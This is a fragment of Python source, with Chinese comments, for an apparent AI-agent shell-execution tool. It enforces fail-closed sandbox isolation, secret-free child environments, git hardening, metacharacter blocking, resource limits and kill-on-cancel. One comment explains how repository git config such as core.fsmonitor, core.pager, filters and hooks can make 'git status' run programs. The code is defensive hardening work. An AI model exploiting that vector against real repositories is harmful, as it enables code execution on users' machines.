    # 若引擎/依赖丢失（effective 会退成 NONE），这里必须**拒跑**，不能顺着
    # 往下走到本地执行 —— 那就是"以为有隔离，实际没有"。
    from app.isolation import Level, resolve_level

    _decision = resolve_level()
    if _decision.requested is Level.CONTAINER:
        if _decision.effective is not Level.CONTAINER:
            return {
                "error": "sandbox unavailable: container isolation requested but not available",
                "reason": "; ".join(_decision.reasons) or "container runtime unavailable",
            }
        from app.isolation.container import exec_in_container

        return await exec_in_container(
            list(args),
            workspace=str(workspace_dir()),
            workdir=str(workspace_dir()),
            timeout=timeout,
        )

    # git 的网络子命令（clone/fetch/pull/push/…）按**独立**的 `git_network` 策略判定：
    # 它不受 network=offline 影响（那个开关管的是工具外呼），默认允许。
    is_git = _normalize_exe(prog) == "git"
    if is_git and rest:
        subcmd = rest[0] if rest and not rest[0].startswith("-") else ""
        if subcmd:
            from app.isolation_policy import git_network_denial

            denial = git_network_denial(subcmd)
            if denial:
                return {"error": f"command blocked: {denial}"}
        # H25：`git` 在白名单里，但它读的是**仓库自带配置** —— `core.fsmonitor` /
        # `core.pager` / `filter.*` / hooks 都能让一条只读的 `git status` 执行程序。
        # 因此 git 走与 `git_status` 等工具**同一条**硬化路径：固定安全 flags +
        # 动态 filter 覆盖 + 探测失败拒绝执行（此处不再有"裸跑 git"的入口）。
        from app.tools.git_tools import harden_shell_git

        hardened, git_error = await harden_shell_git(list(rest))
        if git_error is not None:
            return git_error
        assert hardened is not None  # git_error 为 None 时必然给出 argv
        args = hardened
        prog, rest = args[0], args[1:]

    # git 子进程用 git 专用环境（钉住 GIT_CONFIG_* / 禁 prompt / 禁协议），
    # 其余命令仍用清理后的沙箱环境 —— 两者都不含宿主密钥。
    if is_git:
        from app.tools.git_tools import _git_environment

        child_env = _git_environment()
    else:
        child_env = sandboxed_env()

    # Windows: echo/dir/type 等是 cmd.exe 内置命令，无独立可执行文件，
    # create_subprocess_exec 直执会 WinError 2；用 cmd /c 包裹执行。
    # 安全措施：在包裹前检测 args 中是否包含 shell 元字符（见模块级 _SHELL_META）。
    exe_name = _normalize_exe(prog)
    if sys.platform == "win32" and exe_name not in ("python", "python3"):
        for part in args:
            if _SHELL_META.search(part):
                return {"error": f"command blocked: shell meta-character in argument: {part!r}"}
        prog, rest = os.environ.get("COMSPEC", "cmd.exe"), ["/d", "/s", "/c", *args]

    # S5-2：统一资源限制（POSIX 由 fork 后的子进程施加；Windows 无 resource，靠超时兜底）
    #
    # 档位判定只用于 `child_launch_argv`（把 low_il 变成子进程入口的参数）；
    # 探测失败按"无隔离"兜底，由后续既有路径执行 —— 这条路径本身仍有命令白名单。
    try:
        from app.isolation import resolve_level

        _isolation_decision: Any = resolve_level()
    except Exception as exc:  # noqa: BLE001 — 探测失败按"无隔离"降级
        logger.warning("shell_exec: resolve_level failed: %s", exc)
        _isolation_decision = None

    # **按档位改变执行路径**：`low_il` 及以上必须由**子进程自己**降级 —— 完整性级别
    # 改的是当前进程令牌，且 Windows 没有撤销 API，父进程一旦调用会连引擎一起降级。
    #
    # 原来这里直接把 `prog` 交给 `create_subprocess_exec`，于是 `job` / `low_il`
    # 两档走的是**同一行代码**（`wrap_async_process` 只判
    # `rank < Level.JOB`），用户切档位、状态接口也如实报告新档位，实际执行强度却
    # 一点没变。`child_launch_argv` 把档位变成 argv 的差异，让"切换档位"真正
    # 等于"改变执行路径"。
    exec_argv = [prog, *rest]
    if _isolation_decision is not None:
        try:
            from app.isolation import child_launch_argv

            exec_argv = child_launch_argv(_isolation_decision, exec_argv)
        except Exception as exc:  # noqa: BLE001
            # fail-closed：需要隔离却装不上隔离层时拒绝执行，不退回无隔离路径。
            # 悄悄降级正是"看起来有隔离"的老问题。
            return {"error": f"sandbox unavailable: isolation launcher failed — {exc}"}

    proc = await asyncio.create_subprocess_exec(
        *exec_argv,
        cwd=str(workspace_dir()),
        env=child_env,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.PIPE,
        **_rlimit_kwargs(),
    )
    # Windows：挂进 Job Object。这是 `low_il` 以下（含）唯一覆盖**整棵进程树**的
    # 机制 —— 墙钟 timeout 只能 kill 直接子进程，`cmd /c build.bat` 的孙进程会成孤儿。
    # job 必须持有到进程结束：句柄一关 KILL_ON_JOB_CLOSE 立刻生效（见 wrap_async_process）。
    job = None
    try:
        from app.isolation import COMMAND_LIMITS, resolve_level, wrap_async_process

        job = wrap_async_process(proc, resolve_level(), COMMAND_LIMITS)
    except Exception as exc:  # noqa: BLE001 — 隔离附加失败不应让命令跑不起来
        logger.warning("shell_exec: job object attach failed: %s", exc)
    try:
        # H9：取消/超时都必须**先杀进程再返回**。`await proc.communicate()` 被取消时
        # 只是这个协程停下，子进程照旧跑（POSIX 上没有 Job Object 兜底）—— 那就是
        # "用户点了停止，命令还在写磁盘"。回收逻辑统一在 `communicate_or_cancel` 里。
        from app.agent.cancellation import communicate_or_cancel

        stdout, stderr = await communicate_or_cancel(proc, timeout=timeout)
    except TimeoutError:
        return {"error": "timeout", "timeout": timeout}
    finally:
        # 必须显式关闭：job 句柄泄漏会累积内核对象，且 KILL_ON_JOB_CLOSE 永远不触发
        if job is not None:
            job.close()
    # 批 B 片 5：执行输出按字节上限截断，并**显式标注**截断量（exit_code 不受影响 ——
    # 不能因为输出太大就丢掉"命令到底成功没有"这个最关键的信息）。
    # E1：超限不再"砍掉中段就完事"——完整输出落盘并给出可续取路径。
    stdout_text, stdout_truncated, stdout_log = offload_execute_output(
        stdout.decode("utf-8", errors="replace"), "stdout"
    )
    stderr_text, stderr_truncated, stderr_log = offload_execute_output(
        stderr.decode("utf-8", errors="replace"), "stderr"
    )
    result_payload: dict[str, Any] = {
        "exit_code": proc.returncode,
        "stdout": stdout_text,
        "stderr": stderr_text,
        "truncated": stdout_truncated or stderr_truncated,
    }
    _attach_log_paths(result_payload, stdout_log, stderr_log)
    return result_payload
